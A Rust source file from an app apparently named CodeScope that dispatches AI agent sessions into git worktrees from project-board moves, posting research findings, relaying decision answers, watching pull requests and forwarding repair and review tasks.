//! Dispatch (ADR-0027): after each board read, start a round for every item the user moved
//! into a trigger column, in a worktree of its own with an agent session on it. When a research
//! round's session is idle with its findings written, post them on the issue, then read the
//! answers to its decision points and hand them to the implementation round. Watch that round's
//! pull request, report it on the issue and move the item to In review when it is ready. While
//! nobody reviewed it, hand the round's session a repair when it can't merge, and each comment a
//! teammate with write access writes on it, and post the agent's answer. A review round on it
//! posts the agent's reply on the pull request and reports it again once its session is done.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use anyhow::Context as _;
use codescope_core::agents::claude::live_session;
use codescope_core::agents::claude::telemetry::subagents_written;
use codescope_core::agents::claude::title::TitleWatch;
use codescope_core::board::pool::{
    PoolChoice, PoolTab, PoolWorktree, WorktreeSeen, choose, is_free, opened_by as opened_tab,
};
use codescope_core::board::setup::{
    TakeLeave, WorktreeItem, run_leave, run_pool_setup, run_setup, run_take,
};
use codescope_core::board::dispatch::{
    FINDINGS_FILE, Facts, Folder, FoundSkill, HandoverSession, Hold, OwnPullRequest,
    PostedFindings, ProjectRemotes, REPLY_FILE, ReviewRound, Round, StatusChange, WorktreeDispatch,
    add_dispatch_worktree, add_fork_worktree, add_pull_request_worktree, branch_base, branch_name,
    clear_findings, clear_reply, counts_towards_limit, decide, exclude_handover_files,
    fetch_branch_head, fetch_pull_head, find_skill, fork_branch, fork_push, gigabytes,
    is_plain_branch, launch_with_task, mover_to_check, moves_to_needs_decision, opened_by,
    project_for_item, projects_for_repository, remote_branch_tip, resume_for_task,
    set_fork_push, space_hold, start_offer, start_still_wanted, task_file, task_message,
    track_remote_branch, tracks_same_name, trigger_content_ids, write_task_file,
};
use codescope_core::board::attention::{Attention, Look, Stall, Waiting, is_mid_turn};
use codescope_core::board::answers::{
    Answer, Comment, after_findings, answer_body, answers_section, choices_text, chosen,
    find_answers,
};
use codescope_core::board::findings::{
    DecisionPoint, FileStamp, Outcome, Problem, comment_body, posted_findings, problems_list,
    problems_message, read_findings,
};
use codescope_core::board::forward::{
    ForwardFacts, ForwardStep, Forwarded, authors, forward_message, forward_step, forward_task,
    new_comments, round_comments_since,
};
use codescope_core::board::github::moves_back_from_review;
use codescope_core::board::host::{BoardHost, Host, NewComment, TriggerReads, Viewer};
use codescope_core::board::pull_request::{
    Checks, PostedPullRequest, PullRequest, PullRequestComment, PullRequestHead, PullRequestState,
    moves_to_in_review, pull_request_comment, review_round_worked, round_pull_request,
};
use codescope_core::board::dispatch_settings::{DispatchSettings, ReviewRequest};
use codescope_core::board::error_log::{self, BoardError, ReadChange, read_change};
use codescope_core::board::setup::ScriptFailed;
use codescope_core::board::start_failure::StartFailure;
use codescope_core::board::turn::{OpenPullRequest, reads_pull_request};
use codescope_core::board::reply::{read_reply, reply_problems_message};
use codescope_core::board::repair::{
    Fault, FaultKind, REPAIR_ATTEMPTS, Repair, RepairStep, fault, repair_message, repair_step,
    repair_task,
};
use codescope_core::board::{
    Board, BoardItem, ColumnMapping, ColumnRole, ItemKind, RoleKind, effective_mapping,
    mapped_column,
};
use codescope_core::free_space::{FreeSpace, free_space};
use codescope_core::path_canon::paths_match;
use codescope_core::agents::codex::is_codex_process;
use codescope_core::process_tree::{self, ProcessNames};
use codescope_core::{
    AgentId, AgentProfile, Session, SessionManager, SessionState, Settings, TelemetrySnapshot,
};
use codescope_core::projects::{Project, ProjectKind, ProjectsConfig};
use codescope_core::worktree_create::{
    PendingId, park_dispatch, record_dispatch, record_parked,
    record_pool_worktree, record_posted_findings,
};
use codescope_terminal::TerminalView;
use futures_channel::oneshot;
use gpui::{App, AppContext as _, Context, Entity, SharedString, Window};

use super::{AppShell, ToastKind};

mod cleanup;
mod details;
mod drawer;
mod turns;
pub(crate) use details::{DetailsView, DrawerRead, FindingsView, MoveRow, OthersView};
pub(crate) use drawer::{ItemDrawer, Mark, Needs};
pub(crate) use turns::{DispatchCount, TurnLabel};
use crate::dialogs::confirm::ConfirmSpec;
use crate::guide::{CardState, hold_state, round_state};
use crate::dialogs::new_worktree::sanitize_branch_to_folder;
use crate::notifications::{NotificationKind, NotificationTarget};

const REMOTES_MAX_AGE: Duration = Duration::from_secs(300);
const VIEWER_MAX_AGE: Duration = Duration::from_secs(300);
const WORKFLOWS_MAX_AGE: Duration = Duration::from_secs(600);
const ACCESS_RECHECK_AFTER: Duration = Duration::from_secs(300);
const ACCESS_EXPIRES_AFTER: Duration = Duration::from_secs(600);
/// Text and Enter in one write can reach an agent's prompt as a paste, whose Enter is a newline.
const SUBMIT_AFTER_TYPING: Duration = Duration::from_millis(200);
const LAUNCH_GRACE: Duration = Duration::from_secs(30);
const MAX_REMINDERS: u32 = 3;
const POST_RETRY: Duration = Duration::from_secs(120);
const PULL_REQUEST_READ_EVERY: Duration = Duration::from_secs(30);
/// GitHub registers a push's checks and works out its mergeability a while after the push.
const HEALTHY_BEFORE_REPAIRS_RESET: Duration = Duration::from_secs(120);
const START_RETRY: Duration = Duration::from_secs(120);
const START_RETRIES: u32 = 3;

#[derive(Default)]
pub(crate) struct DispatchState {
    /// Who is signed in to each host, and when that was read.
    viewers: HashMap<Host, (Viewer, Instant)>,
    /// Why the viewer of a host couldn't be read.
    viewer_errors: HashMap<Host, String>,
    /// Write access by `(repository, login)`, both lower case, and when it was read.
    access: HashMap<(String, String), (bool, Instant)>,
    remotes: Vec<ProjectRemotes>,
    remotes_read_at: Option<Instant>,
    /// Item id → the round being started.
    starting: HashMap<String, Round>,
    /// Items of `starting` whose new worktree runs its setup.
    setting_up: HashSet<String>,
    /// Item id → the pool worktree its start, repair or reply is taking (ADR-0038), until its
    /// dispatch is kept on that worktree's row.
    taking: HashMap<String, PathBuf>,
    /// Items whose repair or reply waits for a free pool worktree.
    pool_waits: HashSet<String>,
    /// Worktree path → when its leave failed last, for a worktree its project no longer names
    /// that goes back to the person; `None` while its leave runs.
    giving_back: HashMap<String, Option<Instant>>,
    /// Item id → the start that failed, for the move it was made for.
    failed: HashMap<String, FailedStart>,
    /// Item id → the move whose start tries again by itself, and how often it did so far.
    retried: HashMap<String, (String, u32)>,
    /// Item id → the round a person's move out of its trigger column kept from starting.
    moved_in_setup: HashMap<String, MovedInSetup>,
    /// Item id → the move of a fork's pull request the user confirmed starting.
    fork_confirmed: HashMap<String, String>,
    /// Item id → the move that Start on its card counts as the user's own.
    startable: HashMap<String, String>,
    /// Item id → the move the user gave Start for.
    started: HashMap<String, String>,
    /// Item id → the project the user picked for its next round, out of several with a remote
    /// for its repository.
    project_picked: HashMap<String, String>,
    holds: HashMap<String, Hold>,
    /// Rounds whose findings are being posted.
    posting: HashSet<RoundKey>,
    /// Round → when posting or saving its findings failed, and the card's line about it.
    post_errors: HashMap<RoundKey, (Instant, PostError)>,
    /// Round → what is wrong with its findings and what the session was told.
    reminders: HashMap<RoundKey, Reminder>,
    /// Rounds whose findings wait for the user to free a tab on their worktree, and what holds it.
    findings_held: HashMap<RoundKey, HeldBy>,
    findings_announced: HashSet<RoundKey>,
    /// Content id → the decision points posted on it and the answers so far.
    discussions: HashMap<String, Discussion>,
    /// Items the Decide dialog moved to Ready, until their implementation round starts.
    readied: HashSet<String>,
    /// Item id → the session of its round, and the pull request of an implementation or review
    /// round or of research on an item with one.
    watches: HashMap<String, PullRequestWatch>,
    seen_from_start: HashSet<RoundKey>,
    /// Item id → the cleanup of a dispatch whose work ended.
    cleanups: HashMap<String, cleanup::Cleanup>,
    /// Item id → how long its session has been mid-turn with nothing new.
    stalls: HashMap<String, Stall>,
    /// Item id → the move whose choice the bell rang for.
    choices_rung: HashMap<String, String>,
    /// The drives the bell rang for while starts wait for space on them.
    space_rung: HashSet<String>,
}

/// A start that failed.
struct FailedStart {
    /// The move it was made for.
    trigger_at: String,
    failure: StartFailure,
    /// When it tries again by itself, and that time as the card shows it.
    retry: Option<(Instant, SharedString)>,
}

impl FailedStart {
    fn retry_due(&self, now: Instant) -> bool {
        self.retry.as_ref().is_some_and(|(at, _)| *at <= now)
    }

    /// What went wrong, and when it tries again.
    fn line(&self) -> String {
        match &self.retry {
            Some((_, at)) => format!("{} · tries again at {at}", self.failure.line),
            None => self.failure.line.clone(),
        }
    }

    /// The whole message, and when it tries again, for `board.log`.
    fn logged(&self) -> String {
        match &self.retry {
            Some((_, at)) => format!("{} · tries again at {at}", self.failure.full),
            None => self.failure.full.clone(),
        }
    }
}

/// The start a failure is of: the item on its board, the round, and the move it was made for.
struct StartOf {
    board_url: String,
    item_id: String,
    number: u32,
    round: Round,
    trigger_at: String,
}

impl StartOf {
    fn of(record: &WorktreeDispatch) -> Self {
        Self {
            board_url: record.board_url.clone(),
            item_id: record.item_id.clone(),
            number: record.number,
            round: record.round,
            trigger_at: record.trigger_at.clone(),
        }
    }

    /// What failed, as `board.log` says it.
    fn failed(&self) -> String {
        format!("Couldn't start {} on #{}", self.round.label().to_lowercase(), self.number)
    }
}

/// How long until a start that failed with `failure` tries again by itself, after `tries` such
/// retries for its move; `None` when it waits for *Try again*.
fn retry_after(failure: &StartFailure, tries: u32) -> Option<Duration> {
    (failure.transient && tries < START_RETRIES).then_some(START_RETRY)
}

/// The local time `wait` from now, as `14:32`.
fn clock_after(wait: Duration) -> SharedString {
    let at = SystemTime::now() + wait;
    let secs = at.duration_since(UNIX_EPOCH).map_or(0, |since| since.as_secs());
    crate::notifications::format_hhmm(secs)
}

/// What the board poll knows about a round's session, and about the pull request of an
/// implementation or review round.
#[derive(Default)]
struct PullRequestWatch {
    round: Option<String>,
    reading: bool,
    /// When the last read started, whether it worked or not.
    read_at: Option<Instant>,
    /// When the last read that worked started.
    read_ok_at: Option<Instant>,
    /// What the last read that worked found.
    pull_request: Option<PullRequest>,
    /// Whether the session worked in this round; taken as so for a round started before
    /// CodeScope did.
    busy_seen: bool,
    /// How many prompts the session had at the last look.
    turns: Option<u32>,
    /// When the session last stopped; `None` while it works or has no tab.
    idle_since: Option<Instant>,
    /// The stop the bell rang for since the session last worked.
    rang_for: Option<Instant>,
    /// The research round's stop without a findings file.
    research_stop: Option<ResearchStop>,
    reporting: bool,
    /// Reported on the issue but not saved to `projects.json`.
    reported: Option<PostedPullRequest>,
    report_error: Option<(Instant, String)>,
    moving: bool,
    move_error: Option<(Instant, String)>,
    marking_ready: bool,
    ending_review: bool,
    review_end_error: Option<(Instant, String)>,
    stop_without_result: Option<Instant>,
    review_reply_url: Option<String>,
    review_report_url: Option<String>,
    reply_reminder: Option<Reminder>,
    review_held: Option<HeldBy>,
    settled_since: Option<Instant>,
    repair_follow: HandoverFollow,
    repair_note: Option<RepairNote>,
    repair_rang: Option<(Option<String>, RepairNote)>,
    healthy_since: Option<(String, Instant)>,
    repair_failed_at: Option<Instant>,
    forward_follow: HandoverFollow,
    forward_note: Option<ForwardNote>,
    forward_rang: Option<String>,
    forward_failed_at: Option<Instant>,
    forward_posting: bool,
    forward_post_error: Option<(Instant, String)>,
}

impl DispatchState {
    fn can_write(&self, repository: &str, login: &str, now: Instant) -> Option<bool> {
        usable_access(self.access.get(&access_key(repository, login)), now)
    }

    fn keep_access(&mut self, checked: Vec<((String, String), Option<bool>)>) {
        let now = Instant::now();
        for (key, answer) in checked {
            match answer {
                Some(can_write) => self.access.insert(key, (can_write, now)),
                None => self.access.remove(&key),
            };
        }
    }
}

impl PullRequestWatch {
    fn follow(&mut self, trigger_at: &str, seen_from_start: bool) {
        if self.round.as_deref() == Some(trigger_at) {
            return;
        }
        *self = PullRequestWatch {
            round: Some(trigger_at.to_string()),
            busy_seen: !seen_from_start,
            reading: self.reading,
            read_at: self.read_at,
            read_ok_at: self.read_ok_at,
            pull_request: self.pull_request.take(),
            reporting: self.reporting,
            moving: self.moving,
            marking_ready: self.marking_ready,
            ending_review: self.ending_review,
            forward_posting: self.forward_posting,
            ..PullRequestWatch::default()
        };
    }

    fn track(&mut self, session: Option<(SessionState, u32)>) {
        let Some((state, turns)) = session else {
            self.idle_since = None;
            return;
        };
        let new_turn = self.turns.is_some_and(|seen| turns > seen);
        self.turns = Some(turns);
        match state {
            SessionState::Busy | SessionState::PendingToolUse => {
                self.busy_seen = true;
                self.idle_since = None;
                self.rang_for = None;
            }
            SessionState::Idle if new_turn => {
                self.busy_seen = true;
                self.idle_since = Some(Instant::now());
                self.rang_for = None;
            }
            SessionState::Idle => {
                self.idle_since.get_or_insert_with(Instant::now);
            }
            SessionState::Unknown => self.idle_since = None,
        }
    }

    /// Every 30 s while the item is in In progress or In review or its pull request is open, and
    /// right after the session stops; and for a `posted` pull request until a read works,
    /// wherever the item is, so a move to Ready can tell a review round from an implementation.
    fn read_due(&self, role: Option<ColumnRole>, posted: bool) -> bool {
        let open = self
            .pull_request
            .as_ref()
            .is_some_and(|pr| pr.state == PullRequestState::Open);
        let unread = posted && self.read_ok_at.is_none();
        let watched = open
            || unread
            || matches!(role, Some(ColumnRole::InProgress | ColumnRole::InReview));
        if self.reading || !watched {
            return false;
        }
        let Some(read_at) = self.read_at else {
            return true;
        };
        read_at.elapsed() >= PULL_REQUEST_READ_EVERY
            || self.idle_since.is_some_and(|idle| read_at < idle)
    }

    fn own_pull_request(&self, posted: bool) -> OwnPullRequest {
        if !posted {
            return OwnPullRequest::NotOpened;
        }
        if self.read_ok_at.is_none() {
            return OwnPullRequest::Unread;
        }
        match &self.pull_request {
            Some(pr) if pr.state == PullRequestState::Open => OwnPullRequest::Open,
            _ => OwnPullRequest::Closed,
        }
    }

    /// The session worked and stopped, and a read since then found no pull request.
    fn waits_for_you(&self) -> bool {
        self.pull_request.is_none() && self.stopped_after_work()
    }

    fn stopped_after_work(&self) -> bool {
        self.busy_seen
            && self
                .idle_since
                .zip(self.read_ok_at)
                .is_some_and(|(idle, read)| read > idle)
    }

    fn read_after_stop(&self) -> bool {
        self.idle_since
            .is_none_or(|idle| self.read_ok_at.is_some_and(|read| read > idle))
    }

    fn review_stop(&self) -> Option<Instant> {
        self.idle_since.or(self.settled_since)
    }

    fn stopped_without_result(&self) -> bool {
        self.stop_without_result.is_some() && self.stop_without_result == self.review_stop()
    }

    /// Whether to ring for `stop`: once per stop.
    fn ring_once(&mut self, stop: Option<Instant>) -> bool {
        let first = stop.is_some() && self.rang_for != stop;
        if first {
            self.rang_for = stop;
        }
        first
    }

    /// Take where a research round's sessions stand, with `gone` set while no tab of its own is
    /// left on its worktree, and tell whether to ring. A closed tab rings only when the stop
    /// before it didn't.
    fn note_research(&mut self, session: ResearchSession, gone: bool) -> bool {
        if session == ResearchSession::Settled {
            self.settled_since.get_or_insert_with(Instant::now);
        } else {
            self.settled_since = None;
        }
        let at = match session {
            ResearchSession::NoStop => None,
            ResearchSession::Followed => self.idle_since.filter(|_| self.busy_seen),
            ResearchSession::Settled => self.settled_since,
        };
        self.research_stop =
            at.map(|at| if gone { ResearchStop::Gone(at) } else { ResearchStop::Idle(at) });
        match self.research_stop {
            Some(ResearchStop::Gone(_)) if self.rang_for.is_some() => false,
            stop => self.ring_once(stop.map(ResearchStop::at)),
        }
    }
}

/// Where a research round's sessions stand while its findings file is missing.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ResearchSession {
    /// Nothing stopped short: its findings are written, or a session there works or is held.
    NoStop,
    /// Every session there is done, and the agent's transcript tells its turns apart.
    Followed,
    /// Every session there is done, and nothing tells its turns: no tab of its own, or a bare
    /// shell.
    Settled,
}

/// When a research round stopped without findings, and how its tab was left.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ResearchStop {
    Idle(Instant),
    Gone(Instant),
}

impl ResearchStop {
    fn at(self) -> Instant {
        match self {
            ResearchStop::Idle(at) | ResearchStop::Gone(at) => at,
        }
    }
}

/// Whether the round's pull request is read: a research round has none of its own to look for.
fn watches_pull_request(record: &WorktreeDispatch) -> bool {
    record.round != Round::Research || record.pull_request.is_some()
}

#[derive(Default)]
struct HandoverFollow {
    started: Option<String>,
    worked: bool,
    stopped_at: Option<Instant>,
    turns: Option<u32>,
}

impl HandoverFollow {
    fn start(&mut self, started: String, turns: Option<u32>) {
        *self = HandoverFollow {
            started: Some(started),
            turns,
            ..HandoverFollow::default()
        };
    }

    fn look(&mut self, started: Option<String>, working: bool, turns: Option<u32>) {
        if self.started != started {
            self.started = started;
            self.worked = true;
            self.stopped_at = None;
        }
        let new_turn = turns > self.turns;
        self.turns = turns;
        self.worked |= working || new_turn;
        if working {
            self.stopped_at = None;
        } else if new_turn {
            self.stopped_at = Some(Instant::now());
        } else {
            self.stopped_at.get_or_insert_with(Instant::now);
        }
    }

    fn session(&self, working: bool, active: bool, read_ok_at: Option<Instant>) -> HandoverSession {
        if working {
            return HandoverSession::Busy;
        }
        let read_since_stop = self
            .stopped_at
            .zip(read_ok_at)
            .is_some_and(|(stop, read)| read > stop);
        if active && self.worked && read_since_stop {
            HandoverSession::Stopped
        } else {
            HandoverSession::Idle
        }
    }
}

enum Reach {
    Type {
        terminal: Entity<TerminalView>,
        row: String,
    },
    ResumeIn {
        terminal: Entity<TerminalView>,
        resume: Resume,
    },
    Reopen(Resume),
}

impl Reach {
    fn row(&self) -> &str {
        match self {
            Reach::Type { row, .. } => row,
            Reach::ResumeIn { resume, .. } | Reach::Reopen(resume) => &resume.row,
        }
    }
}

enum Route {
    Session(Reach),
    Launch(Launch),
}

impl Route {
    fn session_or(&self, recorded: Option<&str>) -> Option<String> {
        match self {
            Route::Session(reach) => Some(reach.row().to_string()),
            Route::Launch(_) => recorded.map(str::to_string),
        }
    }
}

fn carried_pull_request(
    round: Round,
    posted: Option<PostedPullRequest>,
    open: Option<&PullRequest>,
) -> Option<PostedPullRequest> {
    let posted = posted.filter(|_| round != Round::Implementation)?;
    let posted = match open {
        Some(pr) if pr.number != posted.number => PostedPullRequest {
            number: pr.number,
            url: pr.url.clone(),
            ..posted
        },
        _ => posted,
    };
    Some(PostedPullRequest {
        in_review: false,
        ..posted
    })
}

fn review_round(record: &WorktreeDispatch, watch: &PullRequestWatch) -> ReviewRound {
    let mut review = record.review.clone().unwrap_or_default();
    review.reply_url = review.reply_url.or_else(|| watch.review_reply_url.clone());
    review.report_url = review.report_url.or_else(|| watch.review_report_url.clone());
    review
}

fn takes_handovers(record: &WorktreeDispatch, watch: &PullRequestWatch) -> bool {
    record.kind == ItemKind::Issue
        && match record.round {
            Round::Implementation => true,
            Round::Review => review_round(record, watch).report_url.is_some(),
            Round::Research => false,
        }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ReviewSession {
    Working,
    Held(HeldBy),
    Claude {
        stopped_after_work: bool,
        stop_checked: bool,
    },
    Settled {
        stop_checked: bool,
    },
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum ReviewStep {
    Wait,
    Held(HeldBy),
    FixReply(Vec<Problem>),
    End {
        reply: Option<String>,
        check_threads: bool,
    },
}

fn review_step(
    pr: &PullRequest,
    review: &ReviewRound,
    reply: Option<Result<Option<String>, Vec<Problem>>>,
    session: ReviewSession,
    parked: bool,
) -> ReviewStep {
    let reply = reply.filter(|_| review.reply_url.is_none());
    let pushed = review.start_head.as_deref().is_some_and(|start| start != pr.head_oid);
    let wrote = matches!(reply, Some(Err(_) | Ok(Some(_))));
    let result = pushed || wrote || review.reply_url.is_some();
    let check_threads = match session {
        ReviewSession::Working | ReviewSession::Claude {
            stopped_after_work: false,
            ..
        } => return ReviewStep::Wait,
        ReviewSession::Held(by) if result => return ReviewStep::Held(by),
        ReviewSession::Held(_) => return ReviewStep::Wait,
        ReviewSession::Claude { stop_checked, .. } | ReviewSession::Settled { stop_checked } => {
            !stop_checked
        }
    };
    match reply {
        Some(Err(_)) if parked => ReviewStep::Wait,
        Some(Err(problems)) => ReviewStep::FixReply(problems),
        Some(Ok(Some(body))) => ReviewStep::End {
            reply: Some(body),
            check_threads: false,
        },
        _ if result || check_threads => ReviewStep::End {
            reply: None,
            check_threads: !result,
        },
        _ => ReviewStep::Wait,
    }
}

struct ReviewEnd {
    api: Result<Box<dyn BoardHost>, String>,
    item_id: String,
    content_id: String,
    kind: ItemKind,
    since: String,
    pr: PullRequest,
    start_head: Option<String>,
    reply: Option<String>,
    check_threads: bool,
}

struct ReviewEnded {
    reply_url: Option<String>,
    report_url: Result<Option<String>, String>,
}

fn post_review_end(end: &ReviewEnd) -> ReviewEnded {
    let mut reply_url = None;
    let report_url = match &end.api {
        Ok(api) => report_review_end(api.as_ref(), end, &mut reply_url),
        Err(err) => Err(err.clone()),
    };
    ReviewEnded {
        reply_url,
        report_url,
    }
}

fn report_review_end(
    api: &dyn BoardHost,
    end: &ReviewEnd,
    reply_url: &mut Option<String>,
) -> Result<Option<String>, String> {
    if end.check_threads {
        let replied_at = api.last_thread_reply(&end.pr.id).map_err(|err| format!("{err:#}"))?;
        let start = end.start_head.as_deref();
        if !review_round_worked(start, &end.pr.head_oid, replied_at.as_deref(), &end.since) {
            return Ok(None);
        }
    }
    if let Some(body) = &end.reply {
        *reply_url = Some(post_once(api, &end.item_id, &end.pr.id, &end.since, body)?);
    }
    let report = pull_request_comment(&end.pr, Round::Review, end.kind);
    post_once(api, &end.item_id, &end.content_id, &end.since, &report).map(Some)
}

fn post_once(
    api: &dyn BoardHost,
    item_id: &str,
    subject_id: &str,
    since: &str,
    body: &str,
) -> Result<String, String> {
    let failed = |err: anyhow::Error| format!("{err:#}");
    let before = api.before_posting(item_id, subject_id, since, body).map_err(failed)?;
    match before.posted {
        Some(url) => Ok(url),
        None => api.add_comment(subject_id, body).map(|new| new.url).map_err(failed),
    }
}

fn own_pull_request(
    record: Option<&WorktreeDispatch>,
    watch: Option<&PullRequestWatch>,
) -> OwnPullRequest {
    let posted = record.is_some_and(|r| r.pull_request.is_some())
        || watch.is_some_and(|w| w.reported.is_some());
    match watch {
        Some(watch) => watch.own_pull_request(posted),
        None if posted => OwnPullRequest::Unread,
        None => OwnPullRequest::NotOpened,
    }
}

fn retry_due(error: &Option<(Instant, String)>) -> bool {
    error.as_ref().is_none_or(|(at, _)| at.elapsed() >= POST_RETRY)
}

/// A round: the board item's id and when the move that started the round was made.
type RoundKey = (String, String);

fn round_key(record: &WorktreeDispatch) -> RoundKey {
    (record.item_id.clone(), record.trigger_at.clone())
}

/// Decision points posted on an item, and the answers on its issue so far.
#[derive(Clone, Default)]
pub(crate) struct Discussion {
    points: Vec<DecisionPoint>,
    answers: Vec<Answer>,
}

/// An item whose decision points wait for answers, as a board read looks them up.
pub(crate) struct DiscussionRead {
    host: Host,
    content_id: String,
    repository: String,
    findings_url: String,
    /// When the research round started; older comments never answer it.
    since: String,
}

/// Where an implementation round finds the answers to the research before it.
struct AnswersFrom {
    findings_url: String,
    since: String,
}

/// What the Decide dialog asks about an item.
pub(crate) struct Decision {
    pub item_id: String,
    pub board_url: String,
    pub content_id: String,
    pub kind: ItemKind,
    pub number: u32,
    pub repository: String,
    pub title: String,
    pub findings_url: String,
    pub points: Vec<DecisionPoint>,
    /// Per point, the option the latest answer chose, else the advice.
    pub choices: Vec<char>,
}

/// An answer the Decide dialog sends.
pub(crate) struct AnswerPost {
    pub item_id: String,
    pub board_url: String,
    pub content_id: String,
    pub kind: ItemKind,
    pub number: u32,
    pub choices: Vec<(String, char)>,
    pub note: String,
    pub move_to_ready: bool,
}

#[derive(Default)]
struct Reminder {
    problems: String,
    /// The version of the file the last reminder was about.
    file: Option<FileStamp>,
    sent: u32,
}

impl Reminder {
    fn note(&mut self, problems: &[Problem], file: FileStamp, can_send: bool) -> bool {
        self.problems = problems_list(problems);
        let due = can_send && self.file != Some(file) && self.sent < MAX_REMINDERS;
        if due {
            self.file = Some(file);
            self.sent += 1;
        }
        due
    }
}

struct Notice {
    title: String,
    detail: String,
}

enum SessionAt {
    Working,
    Held(HeldBy),
    Done(Remind),
}

enum Remind {
    Typing(Entity<TerminalView>),
    Notice,
    Nothing,
}

struct Posting {
    record: WorktreeDispatch,
    path: PathBuf,
    outcome: Outcome,
    points: Vec<DecisionPoint>,
}

struct Posted {
    url: String,
    move_error: Option<String>,
}

/// What a board read needs from the app, taken on the foreground.
pub(crate) struct ReadInput {
    boards: Vec<(String, ColumnMapping, Option<Host>)>,
    /// The viewers read recently enough, by host.
    viewers: HashMap<Host, Viewer>,
    known_access: HashMap<(String, String), bool>,
    /// Local projects as `(id, path)`, when their remotes are due for a read.
    projects: Option<Vec<(String, String)>>,
    /// Set while a worktree holds a dispatch, whose cleanup needs the remotes even when no item
    /// is in a trigger column.
    dispatched: bool,
    discussions: Vec<DiscussionRead>,
    workflows_due: Vec<String>,
}

#[derive(Default)]
pub(crate) struct ReadOutput {
    pub boards: Vec<BoardFetch>,
    viewers: Vec<(Host, Result<Viewer, String>)>,
    /// Write access by `(repository, login)`; `None` where the check failed.
    access: Vec<((String, String), Option<bool>)>,
    remotes: Option<Vec<ProjectRemotes>>,
    /// Discussions by content id; `None` when they weren't read.
    discussions: Option<HashMap<String, Discussion>>,
}

pub(crate) struct BoardFetch {
    pub url: String,
    pub board: Result<Board, String>,
    /// Last moves and linked pull requests of the items in trigger columns; `None` when they
    /// couldn't be read.
    pub triggers: Option<TriggerReads>,
    /// The open pull request of each item in *In progress* or *In review*, by content id; `None`
    /// when it couldn't be read.
    pub turns: Option<HashMap<String, Option<OpenPullRequest>>>,
    pub workflows: Option<Result<Vec<String>, String>>,
}

/// A card's line about dispatch.
pub(crate) struct CardNote {
    /// Which line it is, as the guide explains it.
    pub state: CardState,
    pub text: SharedString,
    pub tone: NoteTone,
    pub action: Option<CardAction>,
}

impl CardNote {
    fn new(state: CardState, text: impl Into<SharedString>, tone: NoteTone) -> Self {
        Self {
            state,
            text: text.into(),
            tone,
            action: None,
        }
    }
}

struct PostError {
    state: CardState,
    text: String,
}

/// A button on a card.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum CardAction {
    Decide,
    ReadyForReview,
    StartFromFork,
    StartHeldMove,
    PickProject,
    CloneAndStart,
    TryAgain,
}

impl CardAction {
    /// The text on its button.
    pub(crate) fn label(self) -> &'static str {
        match self {
            CardAction::Decide => "Decide",
            CardAction::ReadyForReview => "Ready for review",
            CardAction::StartFromFork | CardAction::PickProject => "Start…",
            CardAction::StartHeldMove => "Start",
            CardAction::CloneAndStart => "Clone and start",
            CardAction::TryAgain => "Try again",
        }
    }
}

/// The project the user picked in the dialog for an item several projects could work on.
pub(crate) struct ProjectPick {
    pub board_url: String,
    pub item_id: String,
    pub repository: String,
    pub project_id: String,
    /// Set to keep the pick for every item of the repository on the board.
    pub for_board: bool,
}

#[derive(Clone, Copy, PartialEq, Eq)]
pub(crate) enum NoteTone {
    Working,
    Waiting,
    NeedsYou,
    Failed,
}

struct Start {
    viewer: Viewer,
    board: Board,
    board_url: String,
    item: BoardItem,
    head: Option<PullRequestHead>,
    round: Round,
    trigger_at: String,
    place: Place,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct MovedInSetup {
    round: Round,
    trigger_at: String,
    trigger_column_id: String,
    column_id: Option<String>,
    column_name: String,
}

impl MovedInSetup {
    fn check(
        board: &Board,
        round: Round,
        trigger_at: &str,
        trigger_column_id: &str,
        column_now: Option<&str>,
    ) -> Option<Self> {
        if column_now == Some(trigger_column_id) {
            return None;
        }
        let column_name = column_now.and_then(|id| board.column(id)).map(|c| c.name.clone());
        Some(Self {
            round,
            trigger_at: trigger_at.to_string(),
            trigger_column_id: trigger_column_id.to_string(),
            column_id: column_now.map(str::to_string),
            column_name: column_name.unwrap_or_else(|| "No status".to_string()),
        })
    }

    fn blocks_start_on(&self, moved_at: &str) -> bool {
        self.trigger_at == moved_at
    }

    fn still_shown(&self, column_id: Option<&str>, last_move: Option<&StatusChange>) -> bool {
        let read_before_the_move = column_id == Some(self.trigger_column_id.as_str())
            && last_move.is_none_or(|change| self.blocks_start_on(&change.created_at));
        column_id == self.column_id.as_deref() || read_before_the_move
    }

    fn note(&self) -> CardNote {
        let round = self.round.label().to_lowercase();
        let text = format!("Moved to {} during setup · {round} didn't start", self.column_name);
        CardNote::new(CardState::MovedInSetup, text, NoteTone::Waiting)
    }
}

struct Job {
    host: Host,
    project_id: String,
    repo: PathBuf,
    path: PathBuf,
    branch: String,
    remote: String,
    create: bool,
    folder: Folder,
    pool: Option<PoolPlace>,
    /// The create the sidebar shows as in flight, while `create` runs.
    pending: Option<PendingId>,
    record: WorktreeDispatch,
    assign_to: Option<String>,
    board: Board,
    trigger_column_id: String,
    progress_column_id: String,
    answers_from: Option<AnswersFrom>,
    known_access: HashMap<(String, String), bool>,
    viewer_login: String,
    link_error: Option<String>,
    settings: DispatchSettings,
}

struct Launch {
    project_id: String,
    title: codescope_core::TabTitle,
    agent_id: String,
    command: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TabAtHandover {
    Shell,
    Idle,
    Draft,
    Busy,
    Stopped,
    Other,
}

fn codex_in(running: &[u32], names: &ProcessNames) -> Option<u32> {
    running.iter().copied().find(|pid| names.get(pid).is_some_and(|name| is_codex_process(name)))
}

fn idle_after(turn: Turn) -> Option<bool> {
    match turn {
        Turn::Ended => Some(true),
        Turn::Running => Some(false),
        Turn::Quiet | Turn::Unknown => None,
    }
}

fn running_under(shell: Option<u32>, table: &[(u32, u32)]) -> Option<Vec<u32>> {
    if table.is_empty() {
        return None;
    }
    Some(process_tree::descendants(shell?, table))
}

fn shell_gone(shell: Option<u32>, table: &[(u32, u32)]) -> bool {
    !table.is_empty() && shell.is_some_and(|shell| table.iter().all(|&(pid, _)| pid != shell))
}

struct TabProbe<'a> {
    restarting: bool,
    launched_lately: bool,
    shell_gone: bool,
    running: Option<&'a [u32]>,
    idle: Option<bool>,
    stopped: bool,
    typed: bool,
}

